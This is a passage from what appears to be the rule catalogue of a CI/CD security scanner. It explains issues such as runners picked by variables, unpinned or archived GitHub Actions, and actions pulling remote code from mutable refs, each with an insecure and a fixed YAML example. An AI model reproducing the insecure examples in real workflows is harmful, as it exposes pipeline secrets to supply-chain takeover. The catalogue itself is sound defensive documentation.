      - name: Fetch secrets via Vault
        uses: hashicorp/vault-action@v3
        with:
          url: \${{ vars.VAULT_ADDR }}
          secrets: |
            ci/data/signing token | SIGNING_TOKEN ;`,
      badExampleCaption: "The job reads secrets and runs on `ubuntu-latest`, a GitHub-hosted runner.",
      goodExample: `# .github/workflows/release.yml: ✅ on-demand runner started in the company's account
jobs:
  sign:
    runs-on:
      - runs-on=\${{ github.run_id }}
      - runner=8cpu-linux-x64
    permissions:
      id-token: write
    steps:
      - name: Fetch secrets via Vault
        uses: hashicorp/vault-action@v3
        with:
          url: \${{ vars.VAULT_ADDR }}
          secrets: |
            ci/data/signing token | SIGNING_TOKEN ;`,
      goodExampleCaption: "The labels satisfy an authorized entry `runs-on=*`, `runner=*`. The single-string form `runs-on=${{ github.run_id }}/runner=8cpu-linux-x64` passes too.",
      tips: [
        "One issue per job, and per matrix combination when `runs-on:` comes from `${{ matrix.* }}`.",
        "A label holding an expression is covered only by a pattern that matches whatever value the expression takes: `runs-on=*` covers `runs-on=${{ github.run_id }}`, but `*corp*` does not cover `${{ vars.CORP_RUNNER }}`. No runner registered in advance can carry a label built from the run id, but the label still does not prove who started the runner.",
        "A label shows where a job is routed, not who owns the runner: a repository admin can add a self-hosted runner with any label. A runner group is stronger, since the organization decides which repositories it serves.",
        "GitHub larger runners are GitHub-hosted but use your own labels, so the hosted-runner rule cannot recognize them.",
        "A job that calls a reusable workflow is not judged itself: the called workflow's jobs are.",
        "If the control names a capability the effective capability list does not declare, it reports \"not evaluated\" rather than passing jobs it did not check.",
      ],
      relatedCodes: ["ISSUE-512"],
    },
  },
  "ISSUE-512": {
    code: "ISSUE-512",
    gitlab: {
      title: "Job's runner cannot be known before it runs",
      category: "Access and Authorization",
      severity: "high",
      productScope: "cli",
      controlName: "Jobs must run on authorized runners",
      controlConfigKey: "jobsMustRunOnAuthorizedRunners",
      description:
        "A job the rule applies to asks for a runner through a `$VARIABLE` in its `tags:`, and whether that runner is authorized depends on the value the variable takes at run time.",
      impact:
        "Whoever can set the variable picks the runner, and the job's secrets go to that runner.",
      remediation:
        "Write the job's tags as literal values. A `parallel: matrix` value is expanded and judged per combination, so a matrix can replace the variable.",
      badExample: `# .gitlab-ci.yml: ❌ the tag comes from a variable
deploy:
  tags: [$RUNNER_TAG]
  secrets:
    DATABASE_PASSWORD:
      vault: production/db/password@ops
  script:
    - ./deploy.sh`,
      badExampleCaption: "Plumber cannot tell which runner `$RUNNER_TAG` selects.",
      goodExample: `# .gitlab-ci.yml: ✅ literal tags
deploy:
  tags: [corp, linux]
  secrets:
    DATABASE_PASSWORD:
      vault: production/db/password@ops
  script:
    - ./deploy.sh`,
      tips: [
        "The issue is raised only when the variable decides the outcome: when no authorized entry is satisfied without guessing its value, or when it could hold a forbidden or hosted tag. If the job's literal tags already satisfy an entry and the variable could hold nothing forbidden, it passes.",
      ],
      relatedCodes: ["ISSUE-511"],
    },
    github: {
      title: "Job's runner cannot be known before it runs",
      category: "Access and Authorization",
      severity: "high",
      productScope: "cli",
      controlName: "Jobs must run on authorized runners",
      controlConfigKey: "jobsMustRunOnAuthorizedRunners",
      description:
        "A job the rule applies to asks for a runner through an expression in `runs-on:`, such as `${{ inputs.runner }}` or `${{ vars.RUNNER }}`, and whether that runner is authorized depends on the value the expression takes at run time.",
      impact:
        "Whoever can set the input or variable picks the runner, and the job's secrets go to that runner.",
      remediation:
        "Write the job's runner as literal labels, or keep the expression inside a label an authorized entry covers whatever its value, such as `runs-on=${{ github.run_id }}` under `runs-on=*`. A matrix value is expanded and judged per combination.",
      badExample: `# .github/workflows/deploy.yml: ❌ the runner comes from a workflow input
on:
  workflow_dispatch:
    inputs:
      runner:
        type: string
jobs:
  deploy:
    runs-on: \${{ inputs.runner }}
    steps:
      - run: ./deploy.sh
        env:
          TOKEN: \${{ secrets.DEPLOY_TOKEN }}`,
      badExampleCaption: "Plumber cannot tell which runner `inputs.runner` selects.",
      goodExample: `# .github/workflows/deploy.yml: ✅ literal labels
jobs:
  deploy:
    runs-on: [self-hosted, corp, linux]
    steps:
      - run: ./deploy.sh
        env:
          TOKEN: \${{ secrets.DEPLOY_TOKEN }}`,
      tips: [
        "The issue is raised only when the expression decides the outcome: when no authorized entry is satisfied without guessing its value, or when it could hold a forbidden or hosted label.",
        "A label is compared through the literal text around its expressions, so `runs-on=${{ inputs.x }}` can never become `ubuntu-latest`. `github.run_id`, `run_number` and `run_attempt` only hold digits, so the on-demand runner label never raises this issue.",
        "`runs-on` built from `${{ matrix.* }}` is expanded instead: each combination is judged under ISSUE-511.",
      ],
      relatedCodes: ["ISSUE-511"],
    },
  },
  "ISSUE-701": {
    code: "ISSUE-701",
    github: {
      title: "Third-party action is not pinned by commit SHA",
      category: "Third-party actions",
      severity: "high",
      controlName: "Third-party actions must be pinned by commit SHA",
      controlConfigKey: "actionsMustBePinnedByCommitSha",
      description:
        "A workflow step (or a job-level reusable-workflow call) references a third-party action by a mutable ref (tag like `v4` or branch like `main`) instead of a 40-character commit SHA. A tag backed by an immutable release is accepted: it can never be moved or deleted. So are the steps of a repository that commits a workflow lockfile (`.github/workflows/actions.lock`): the runner executes the commits the lockfile records.",
      impact:
        "Tag and branch refs are mutable. The March 2025 `tj-actions/changed-files` compromise (CVE-2025-30066) retagged a stable version to point at malicious code that exfiltrated repo secrets from every CI run consuming the action, and there were thousands of them.",
      remediation:
        "Replace each `uses: owner/repo@vX` with `uses: owner/repo@<40-char-sha>  # vX.Y.Z`, or, when the action publishes immutable releases, reference the exact released tag (`uses: owner/repo@v4.2.1`). Use Dependabot or Renovate to bump the SHA when upstream releases. For steps you can also commit a [workflow dependency lockfile](https://docs.github.com/actions/concepts/security/workflow-dependency-lockfiles): your workflow files keep their readable tags and GitHub runs the commits the lockfile records. To set one up:",
      remediationSteps: [
        {
          title: "Install the GitHub CLI extension: `gh extension install github/gh-actions-lock`.",
          detail:
            "Workflow lockfiles are a GitHub public preview. They are not available on GitHub Enterprise Server, and a workflow that uses a local-path action (`uses: ./…`) cannot be onboarded yet: pin its steps by SHA instead.",
        },
        {
          title: "Run `gh actions-lock` at the root of the repository and commit `.github/workflows/actions.lock`.",
          detail:
            "The file's `workflows:` map lists each onboarded workflow and the `owner/repo@ref` references it uses. Its `dependencies:` map resolves each reference to a commit SHA, the owner and repository ids, and the actions that action calls in turn. Your workflow files stay as they are.",
        },
        {
          title: "GitHub then runs the locked commit, whatever the tag points at.",
          detail:
            "At job start the runner uses the commit recorded in the lockfile even if the tag was moved, and checks the ids so a renamed or recreated repository cannot stand in for the original. It refuses to start an onboarded workflow when a dependency has no entry or the file is malformed, so a stale lockfile stops the run before any unpinned code executes. That is why Plumber only checks that the file is present.",
        },
        {
          title: "Re-run `gh actions-lock` whenever an action changes, and verify the lockfile in CI with `gh actions-lock --verify`.",
          detail:
            "A Dependabot or Renovate bump of a `uses:` line must regenerate the lockfile in the same pull request. `--verify` fails when the lockfile is out of sync with the workflows, or when a locked commit no longer matches upstream (moved tag, renamed or replaced repository).",
        },
        {
          title: "Pin reusable-workflow calls by SHA or by an immutable release tag.",
          detail:
            "The lockfile schema does not cover job-level `uses: owner/repo/.github/workflows/x.yml@ref` calls, so a mutable ref there is still reported. The steps of a reusable workflow defined in another repository are governed by that repository's lockfile, which Plumber does not read: they are still judged.",
        },
      ],
      badExample: `# .github/workflows/test.yml: ❌ Mutable refs everywhere
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: tj-actions/changed-files@v45
      - uses: some-third-party/action@main`,
      badExampleCaption: "Any of these tags can be moved upstream and start serving different code.",
      goodExample: `# .github/workflows/test.yml: ✅ Pinned by SHA
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: tj-actions/changed-files@cc733854b1f224978ef800d29e4709d5ee2883e4 # v46.0.5
      - uses: some-third-party/action@a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4 # v2.1.0`,
      goodExampleCaption: "Every `uses:` carries a full SHA; the trailing comment names the release.",
      tips: [
        "A tag backed by an [immutable release](https://docs.github.com/en/code-security/supply-chain-security/understanding-your-software-supply-chain/immutable-releases) counts as pinned, for steps and reusable workflows. Only the exact released tag qualifies: `docker/build-push-action@v7.4.0` is accepted, the floating `@v7` (no release behind it) is not, and neither is a tag that a same-named branch shadows. Plumber reads the release with `GET /repos/{owner}/{repo}/releases/tags/{tag}`, so this needs a GitHub token. Without one, or when the release cannot be read, the reference is reported. Accepted references are listed in the JSON report under `actionPinningResult.immutableReleaseRefs` with `pinnedVia: immutable_release`.",
        "When the analyzed branch commits `.github/workflows/actions.lock`, the steps of the repository's own jobs count as pinned, same-repository reusable workflows included. Plumber checks only that the file is there: GitHub refuses to start a workflow the lockfile does not fully cover. Reusable-workflow calls and the steps of another repository's reusable workflow are still judged. The JSON report names the file under `actionPinningResult.workflowLockfile`, lists the accepted references under `workflowLockfileRefs` with `pinnedVia: workflow_lockfile`, and counts them in `metrics.actionRefsWorkflowLockfile`.",
        "List `actions` and `github` under `trustedOwners` to skip the rule for first-party GitHub-owned actions. Case does not matter in the owner and repository (`actions` covers `Actions/checkout`); an entry with a path below the repository matches that path exactly.",
        "Local actions (`uses: ./.github/actions/foo`) are exempt from this rule because the local reference itself lives in the same repo, but a third-party action it pulls in through that local composite is judged like any other nested reference.",
        "This control skips `uses: docker://…` steps and leaves them out of `actionRefsTotal` / `actionRefsUnpinned`. ISSUE-101, ISSUE-102 and ISSUE-103 judge their images.",
        "Pair with ISSUE-702, ISSUE-707 and ISSUE-709 for a complete supply-chain ruleset (archived repos, impostor SHAs, stale pins).",
        "This control also judges references pulled in by a composite action or a called workflow, at the same severity, with the chain in the message and a link to the container. See [Nested references](/docs/cli/github#nested-references).",
      ],
      relatedCodes: ["ISSUE-702", "ISSUE-707", "ISSUE-708", "ISSUE-709", "ISSUE-703"],
    },
  },

  "ISSUE-702": {
    code: "ISSUE-702",
    github: {
      title: "Action is hosted in an archived repository",
      category: "Third-party actions",
      severity: "high",
      controlName: "Actions must not reference archived repositories",
      controlConfigKey: "actionsMustNotBeArchived",
      description:
        "A workflow step uses a third-party action (`uses: owner/repo@ref`) whose upstream repository is archived on GitHub. Plumber scans committed `.github/workflows/*.{yml,yaml}` and the definitions of the composite actions and called workflows those files reference, queries `GET /repos/{owner}/{repo}` for the `archived` flag, and caches one result per `owner/repo` (not per ref). Requires `gh auth login` or `GH_TOKEN`; without authentication the control abstains and emits no finding.",
      impact:
        "Archived repositories don't receive security fixes. Any vulnerability discovered after the archive date stays open forever, but the action keeps running inside your workflow with whatever permissions you grant it. Pinning by SHA does not save the caller either: the last maintainer (or whoever later acquires the namespace) can still push new code under the same repository name.",
      remediation:
        "Replace the archived action with a maintained alternative, fork it and patch it yourself, or vendor the action's source into your repository under `.github/actions/`. If the action is small enough to read in one sitting, inlining the equivalent shell logic removes the supply-chain dependency entirely.",
      badExample: `# .github/workflows/release.yml: ❌ Archived upstream
jobs:
  release:
    runs-on: ubuntu-latest
    steps:
      - uses: archived-org/release-action@v1   # repo archived 2023`,
      badExampleCaption: "The upstream repo is archived; the SHA-pinned version is frozen too, including its bugs.",
      goodExample: `# .github/workflows/release.yml: ✅ Maintained alternative
jobs:
  release:
    runs-on: ubuntu-latest
    steps:
      - uses: softprops/action-gh-release@01570a1f39cb168c169c802c3bceb9e93fb10974 # v2`,
      goodExampleCaption: "Active project receiving updates.",
      tips: [
        "Scope is step-level `uses:` in your workflow files only. Job-level reusable-workflow `uses:` lines, local `./.github/actions/*`, and `docker://` steps are out of scope.",
        "Without `gh` / `GH_TOKEN`, the rule abstains on every ref (degraded contract, no false positives). This is not a clean pass.",
        "Also reads the definitions of the composite actions and called workflows that those workflow files reference, not only what is committed under `.github/workflows/` in the analyzed ref.",
        "The PBOM tags each archived include with `archived: true` (JSON) / `plumber:archived` (CycloneDX) so dashboards can dedupe across multiple callers of the same abandoned action.",
        "This control also judges references pulled in by a composite action or a called workflow, at the same severity, with the chain in the message and a link to the container. See [Nested references](/docs/cli/github#nested-references).",
      ],
      status: "shipping",
      relatedCodes: ["ISSUE-701", "ISSUE-703"],
    },
  },

  "ISSUE-707": {
    code: "ISSUE-707",
    github: {
      title: "Pinned SHA does not exist in upstream repository",
      category: "Third-party actions",
      severity: "critical",
      controlName: "Pinned Upstream Actions must exist",
      controlConfigKey: "actionRefsMustExistUpstream",
      description:
        "A workflow pins an action to a SHA that does not exist in the upstream repository's commit history (or in any of its branches/tags).",
      impact:
        "A typo (the runner silently falls back to the default branch) or a commit that was removed or never pushed upstream, so the pin resolves nowhere. Fires only when the API confirms the commit is absent from a repo Plumber can read; a SHA it cannot verify (private repo, rate limit, network) is left alone, so a valid pin is never mislabeled. It does not detect a fork-network impostor commit (one pushed to a fork of the upstream repo), which GitHub serves as present from the parent.",
      remediation:
        "Resolve the action's current latest release upstream, copy its real SHA, and update the `uses:` line accordingly.",
      badExample: `# .github/workflows/test.yml: ❌ SHA missing upstream
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: owner/repo@deadbeefdeadbeefdeadbeefdeadbeefdeadbeef
        # ^ not present in owner/repo's history`,
      badExampleCaption: "The pinned SHA does not exist in the upstream repository's history.",
      goodExample: `# .github/workflows/test.yml: ✅ SHA resolves upstream
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: owner/repo@a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4 # v2.1.0`,
      goodExampleCaption: "SHA matches a real tagged commit upstream.",
      tips: [
        "Get the right SHA with `gh api repos/OWNER/REPO/git/refs/tags/vX.Y.Z`.",
        "This rule needs upstream lookup: running offline or against a private upstream where the token has no access will report `partialControls` (abstain).",
        "This control also judges references pulled in by a composite action or a called workflow, at the same severity, with the chain in the message and a link to the container. See [Nested references](/docs/cli/github#nested-references).",
      ],
      relatedCodes: ["ISSUE-701", "ISSUE-708"],
    },
  },

  "ISSUE-708": {
    code: "ISSUE-708",
    github: {
      title: "Action version comment does not match the resolved SHA",
      category: "Third-party actions",
      severity: "medium",
      controlName: "Action version comment must match SHA",
      controlConfigKey: "actionPinCommentsMustMatchSha",
      description:
        "The `# vX.Y.Z` comment after a SHA-pinned action does not correspond to the SHA the ref actually resolves to upstream.",
      impact:
        "A wrong comment misleads reviewers and Dependabot/Renovate. Someone reading the file thinks they're on v4.2.0 when they're actually on a v3.x SHA, and the next 'bump v4.2.0 → v4.3.0' PR silently jumps two majors.",
      remediation:
        "Update the comment to the version that actually corresponds to the SHA, or update the SHA to the latest of the version named in the comment.",
      badExample: `# .github/workflows/test.yml: ❌ Comment lies
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v3
        # ^ but that SHA is actually v4.2.2`,
      badExampleCaption: "The comment says v3; the SHA is from v4.2.2.",
      goodExample: `# .github/workflows/test.yml: ✅ Comment matches SHA
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2`,
      goodExampleCaption: "Comment names the exact tag that resolves to the pinned SHA.",
      tips: [
        "Dependabot keeps the comment in sync automatically when updating SHA pins.",
        "If you write the comment by hand, run `gh api repos/OWNER/REPO/commits/<sha>` and check the `committer.date` / surrounding tag.",
        "This control also judges references pulled in by a composite action or a called workflow, at the same severity, with the chain in the message and a link to the container. See [Nested references](/docs/cli/github#nested-references).",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-701", "ISSUE-707", "ISSUE-709"],
    },
  },

  "ISSUE-709": {
    code: "ISSUE-709",
    github: {
      title: "Pinned action is stale relative to the latest release",
      category: "Third-party actions",
      severity: "low",
      controlName: "Pinned actions must not be stale",
      controlConfigKey: "actionPinsMustNotBeStale",
      description:
        "An action is pinned by SHA but the SHA is several releases behind the latest upstream tag.",
      impact:
        "Pin-by-SHA without an update cadence means missed security fixes from upstream. A `v4.0.0` SHA from 2023 doesn't include the 2025 security patches every other consumer already has.",
      remediation:
        "Update the pinned SHA to the latest stable release of the action. Dependabot or Renovate can automate this with PRs you can review individually.",
      badExample: `# .github/workflows/test.yml: ❌ Far behind latest
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@8e5e7e5ab8b370d6c329ec480221332ada57f0ab # v3.5.2
        # ^ latest is v4.2.2 (multiple security fixes since)`,
      badExampleCaption: "Action pinned to a 2-year-old SHA; upstream has shipped multiple security releases since.",
      goodExample: `# .github/workflows/test.yml: ✅ Up-to-date
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2`,
      goodExampleCaption: "Pinned to the latest stable release.",
      tips: [
        "Enable Dependabot for `package-ecosystem: github-actions` to get automatic update PRs.",
        "The stale-window threshold is configurable via `actionsMustBePinnedByCommitSha.staleAfterReleases`.",
        "This control also judges references pulled in by a composite action or a called workflow, at the same severity, with the chain in the message and a link to the container. See [Nested references](/docs/cli/github#nested-references).",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-701", "ISSUE-708"],
    },
  },

  "ISSUE-402": {
    code: "ISSUE-402",
    github: {
      title: "Action ref collides with both a tag and a branch upstream",
      category: "Pipeline Composition",
      severity: "medium",
      productScope: "cli",
      controlName: "Actions must not use ambiguous tag/branch refs",
      controlConfigKey: "externalRefsMustNotCollide",
      description:
        "A workflow uses a symbolic action ref (e.g. `uses: owner/repo@v1`) where the same name exists upstream as both a tag and a branch.",
      impact:
        "GitHub's ref-resolution order makes the outcome implementation-defined and timing-dependent. An attacker who can push to a branch named `v1` upstream may be able to have CI pick the branch over the tag under specific conditions, swapping a release for arbitrary code.",
      remediation:
        "Pin the action to a 40-character commit SHA, which is unambiguous. Alternatively, ask the upstream maintainer to remove one of the two colliding refs.",
      badExample: `# .github/workflows/test.yml: ❌ Ambiguous ref
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: owner/repo@v1
        # ^ \`v1\` exists as both a tag AND a branch upstream`,
      badExampleCaption: "The action ref resolves to either a tag or a branch depending on GitHub's internal order.",
      goodExample: `# .github/workflows/test.yml: ✅ SHA-pinned removes the ambiguity
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: owner/repo@a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4 # v1.0.0`,
      goodExampleCaption: "Pin by SHA, so refs don't matter.",
      tips: [
        "This rule fires regardless of the `actionsMustBePinnedByCommitSha` opt-in, since collisions are a clear bug.",
        "Upstream maintainers should delete the branch (or rename the tag) to clear the collision for all consumers.",
        "This control also judges references pulled in by a composite action or a called workflow, at the same severity, with the chain in the message and a link to the container. See [Nested references](/docs/cli/github#nested-references).",
      ],
      status: "shipping",
      relatedCodes: [],
    },
    gitlab: {
      title: "Include ref collides with both a tag and a branch upstream",
      category: "Pipeline Composition",
      severity: "medium",
      productScope: "cli",
      controlName: "Includes must not use ambiguous tag/branch refs",
      controlConfigKey: "externalRefsMustNotCollide",
      description:
        "A pipeline `include:` pins a symbolic ref (an `include:project` with `ref: v1`, or a CI/CD component `@v1`) where the same name exists upstream as both a tag and a branch.",
      impact:
        "GitLab resolves the tag first, so the pipeline pulls the tagged revision today, but a tag deletion, a rename, or a typo can switch the binding to the mutable branch, which tracks every push. The included template runs in your pipeline with your CI/CD variables and tokens, so the ambiguity is a supply-chain landmine: a reviewer cannot tell from the YAML which of the two revisions will run.",
      remediation:
        "Pin the include to a 40-character commit SHA, which is unambiguous (a commit SHA also takes precedence over a same-named tag). Alternatively, ask the upstream maintainer to remove one of the two colliding refs.",
      badExample: `# .gitlab-ci.yml: ❌ Ambiguous ref
include:
  - project: my-group/ci-templates
    ref: v1
    file: /templates/build.yml
    # ^ \`v1\` exists as both a tag AND a branch upstream`,
      badExampleCaption: "The include ref resolves to either the tag or the branch depending on GitLab's resolution order.",
      goodExample: `# .gitlab-ci.yml: ✅ SHA-pinned removes the ambiguity
include:
  - project: my-group/ci-templates
    ref: a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4
    file: /templates/build.yml`,
      goodExampleCaption: "Pin by commit SHA, so a tag/branch collision no longer matters.",
      tips: [
        "API-backed: the collector probes the source project's tag and branch namespaces and fires only on a confirmed double-hit. Without a token (or on a failed probe) the control abstains, with no false positives.",
        "Applies to CI/CD component `@version` refs too, since components resolve the version against the same tag and branch namespaces.",
      ],
      status: "shipping",
      relatedCodes: ["ISSUE-404"],
    },
  },

  "ISSUE-703": {
    code: "ISSUE-703",
    github: {
      title: "Action version carries a published security advisory",
      category: "Third-party actions",
      severity: "critical",
      controlName: "Actions must not carry known CVEs",
      controlConfigKey: "actionsMustNotCarryKnownCVEs",
      description:
        "A step-level `uses: owner/repo@ref` in committed workflow YAML matches a published GitHub Advisory Database entry for the `actions` ecosystem. Plumber queries `/advisories?ecosystem=actions&affects=<owner>/<repo>` once per `owner/repo` (cached). Exact tags (`@v4.1.0`) and SHA-resolved versions are point-checked against each advisory's `vulnerable_version_range`. Moving partial tags (`@v4`, `@v4.1`) are span-checked across the whole release series they can float across, so a partial tag is only reported when the **entire** span is vulnerable: `@v4` floating to `v4.3.0` does not match `>= 4.0.0, < 4.1.3`. A ref that cannot be resolved to a release version (a commit SHA with no matching release tag, or a mutable non-numeric tag such as `@rc` / `@main` / `@latest`) abstains and surfaces a 'could not verify' warning instead of matching every advisory for that repo. Requires `gh` / `GH_TOKEN`; without auth the control abstains.",
      impact:
        "A known-vulnerable action running in CI means the workflow inherits the published vulnerability class (RCE, secret exfiltration, privilege escalation, depending on the advisory). The blast radius is the union of the job's permissions and the secrets the workflow can read.",
      remediation:
        "Upgrade to a version outside the advisory's affected range (the advisory page lists a fixed-in version) and re-pin by SHA so a future retag cannot silently revert the fix. Configure Dependabot with `package-ecosystem: github-actions` to receive PR alerts when new advisories land against actions you already use.",
      badExample: `# .github/workflows/release.yml: ❌ Affected by GHSA-mrrh-fwg8-r2c3
jobs:
  release:
    runs-on: ubuntu-latest
    steps:
      - uses: tj-actions/changed-files@v45.0.0   # CVE-2025-30066`,
      badExampleCaption: "The pinned version is in the affected range of a published advisory.",
      goodExample: `# .github/workflows/release.yml: ✅ Patched version pinned by SHA
jobs:
  release:
    runs-on: ubuntu-latest
    steps:
      - uses: tj-actions/changed-files@cc733854b1f224978ef800d29e4709d5ee2883e4 # v46.0.5`,
      goodExampleCaption: "Patched release pinned by SHA.",
      tips: [
        "Exact tags (`@v45.2.0`) and SHA-resolved versions are point-checked against the advisory range. Moving partial tags (`@v45`, `@v45.2`) are span-checked across the whole release series and only fire when the entire span is vulnerable.",
        "SHA pins are resolved through the repo's tag list to the most specific tag that points at the commit, so a moving major alias never shadows the exact release. A SHA without a resolvable release tag (and mutable non-numeric tags like `@rc` / `@main`) abstains with a 'could not verify' warning rather than flagging every advisory for that `owner/repo`.",
        "Same scope limits as ISSUE-702: step `uses:` only, static YAML. Reads the definitions of the composite actions and called workflows those files reference too, not only what is committed under this repo's `.github/workflows/`.",
        "Without API auth the rule abstains (not a pass). Pair with Dependabot `package-ecosystem: github-actions` for ongoing alerts.",
        "The PBOM tags affected includes with `hasCve: true` plus `advisories: [GHSA-…]` (JSON) / `plumber:has-cve` plus `plumber:advisories` properties (CycloneDX).",
        "This control also judges references pulled in by a composite action or a called workflow, at the same severity, with the chain in the message and a link to the container. See [Nested references](/docs/cli/github#nested-references).",
      ],
      status: "shipping",
      relatedCodes: ["ISSUE-701", "ISSUE-702", "ISSUE-709"],
    },
  },

  "ISSUE-711": {
    code: "ISSUE-711",
    github: {
      title: "Action duplicates a runner built-in",
      category: "Third-party actions",
      severity: "low",
      controlName: "Avoid actions that duplicate runner built-ins",
      controlConfigKey: "actionsMustNotDuplicateRunnerBuiltins",
      description:
        "A workflow installs a third-party action that re-implements functionality already provided by the runner image (e.g. installing the `gh` CLI when it's pre-installed, or `jq` when GitHub-hosted runners include it).",
      impact:
        "Every third-party action is supply-chain surface. A `gh` or `jq` installer action provides no value over `run: gh ...` / `run: jq ...` directly, but each adds a fresh dependency you'd need to audit on every release.",
      remediation:
        "Remove the action and call the runner's built-in tool directly from a `run:` step.",
      badExample: `# .github/workflows/release.yml: ❌ Reinventing the runner's gh CLI
jobs:
  release:
    runs-on: ubuntu-latest
    steps:
      - uses: cli/cli-action@v1   # gh is already on the runner
        with:
          gh_args: release create v1.0.0`,
      badExampleCaption: "A third-party wrapper around `gh`: extra supply-chain surface for no gain.",
      goodExample: `# .github/workflows/release.yml: ✅ Use the runner's gh directly
jobs:
  release:
    runs-on: ubuntu-latest
    permissions:
      contents: write
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - run: gh release create v1.0.0
        env:
          GH_TOKEN: \${{ github.token }}`,
      goodExampleCaption: "Calls the pre-installed `gh` directly.",
      tips: [
        "GitHub-hosted runners come with `gh`, `jq`, `yq`, `aws`, `gcloud`, `kubectl`, `docker` and many others pre-installed. See https://github.com/actions/runner-images.",
        "Self-hosted runners can vary. Check what's on yours before disabling the rule.",
        "This control also judges references pulled in by a composite action or a called workflow, at the same severity, with the chain in the message and a link to the container. See [Nested references](/docs/cli/github#nested-references).",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-701"],
    },
  },

  "ISSUE-713": {
    code: "ISSUE-713",
    github: {
      title: "Action comes from an unauthorized source",
      category: "Third-party actions",
      severity: "high",
      controlName: "Actions must come from authorized sources",
      controlConfigKey: "githubActionMustComeFromAuthorizedSources",
      description:
        "A workflow references a GitHub Action whose source is not authorized. The control checks every step-level `uses: owner/repo@ref` and every job-level reusable-workflow `uses:`, and flags any reference that is not trusted by one of:",
      descriptionPoints: [
        "a GitHub-official owner (`actions/*`, `github/*`, in any letter case, trusted by default)",
        "the same org/user as the scanned repository (`trustSameOrgActions`, trusted by default)",
        "the `trustedGithubActions` allowlist (exact `owner/repo` or `owner/*` wildcard)",
        "a `minimumStars` floor (when set, the action's upstream repository has at least that many stars)",
      ],
      impact:
        "Every third-party action runs inside the caller workflow with its `GITHUB_TOKEN` and secrets, so an unvetted owner is a direct supply-chain entry point. This was the vector behind the `tj-actions/changed-files` compromise (CVE-2025-30066). The `minimumStars` floor additionally catches the rename/re-creation squat, where an attacker re-registers a once-trusted repository name with no history.",
      remediation:
        "Use an action from an authorized source. Keep `trustGithubOfficialActions` on for `actions/*` and `github/*`, add trusted owners or actions to `trustedGithubActions` (exact `owner/repo` or `owner/*`), and optionally set `minimumStars` to require a popularity threshold. Vendoring the action into a local `./.github/actions/…` directory removes the external dependency entirely.",
      badExample: `# .github/workflows/ci.yml: ❌ Actions from unvetted owners
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4              # official: trusted
      - uses: random-dev/handy-action@v1       # unknown owner: flagged
      - uses: tj-actions/changed-files@v45     # not on the allowlist: flagged
  deploy:
    # Job-level reusable workflow from an unauthorized owner: flagged.
    uses: acme/shared-workflows/.github/workflows/deploy.yml@main`,
      badExampleCaption:
        "Only `actions/checkout` is trusted; the two third-party steps and the reusable-workflow call all come from unauthorized owners.",
      goodExample: `# .github/workflows/ci.yml: ✅ Only authorized sources
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4              # official
      - uses: mycompany/handy-action@v1        # allowed via mycompany/*
      - uses: jdx/mise-action@v2               # allowed by exact entry`,
      goodExampleCaption:
        "Every `uses:` resolves to an official owner, your own org, an allowlist match, or (when enabled) a starred repo.",
      tips: [
        "Trust is satisfied by ANY of: a GitHub-official owner (`actions/*`, `github/*`, on by default), the scanned repo's own org (`trustSameOrgActions`, on by default), a `trustedGithubActions` match, or, when `minimumStars > 0`, enough stars on the action repo.",
        "`trustSameOrgActions` trusts actions whose owner matches the scanned repository's owner (case-insensitive). It abstains when the repo owner is unknown (e.g. no GitHub remote), so it never grants trust on missing data.",
        "`trustedGithubActions` accepts an exact `owner/repo` (`jdx/mise-action`) or an `owner/*` whole-org wildcard (`mycompany/*`), in any letter case: `mycompany/*` also covers `MyCompany/deploy`. Bare owners and arbitrary globs are not supported.",
        "Job-level reusable-workflow calls (`jobs.<id>.uses`) are checked too, but only against the official-owner and allowlist rules, since they carry no star metadata.",
        "`minimumStars` reads star counts from the GitHub API and needs `gh` / `GH_TOKEN`. Without it, a reference falls back to the allowlist rather than being flagged on missing data.",
        "Local actions (`uses: ./.github/actions/foo`) and `docker://` image steps are always exempt.",
        "This control also judges references pulled in by a composite action or a called workflow, at the same severity, with the chain in the message and a link to the container. See [Nested references](/docs/cli/github#nested-references).",
      ],
      status: "shipping",
      relatedCodes: ["ISSUE-701", "ISSUE-702", "ISSUE-703"],
    },
  },

  "ISSUE-714": {
    code: "ISSUE-714",
    github: {
      title: "Action fetches and runs remote code from a mutable ref",
      category: "Third-party actions",
      severity: "high",
      controlName: "Actions must not execute mutable remote code",
      controlConfigKey: "actionsMustNotExecuteMutableRemoteCode",
      description:
        "A third-party action's own source fetches a script from a moving ref of another repository: a branch such as `main`/`master`, not a tag or commit SHA and executes it at runtime without verifying the download against a checksum. Pinning the action by commit SHA does not reach this: the fetched code lives upstream, where nothing is committed at the point your pin can see. The canonical example is `anchore/scan-action`, which [downloads and runs](https://github.com/anchore/scan-action/blob/e1165082ffb1fe366ebaf02d8526e7c4989ea9d2/action.js#L39) `grype`'s `install.sh` from that repo's `main` branch.",
      impact:
        "If that upstream branch is retagged or compromised, the changed script runs in your job with its `GITHUB_TOKEN` and secrets: no pull request, no new SHA, nothing your pin or review can catch.",
      remediation:
